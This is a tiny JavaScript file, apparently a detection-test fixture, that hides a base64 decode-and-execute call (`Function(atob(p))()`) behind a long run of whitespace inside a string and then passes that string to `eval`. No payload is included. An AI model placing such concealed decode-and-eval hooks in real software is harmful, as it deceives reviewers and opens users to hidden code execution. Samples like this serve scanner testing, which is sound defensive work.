// FIXTURE ONLY — synthetic detection test sample, not real malware
const doc = '/*| a |\n| b |\n| c |*/0                                                                                                                        |Function(atob(p))()';
Reflect.apply(eval, null, [doc]);
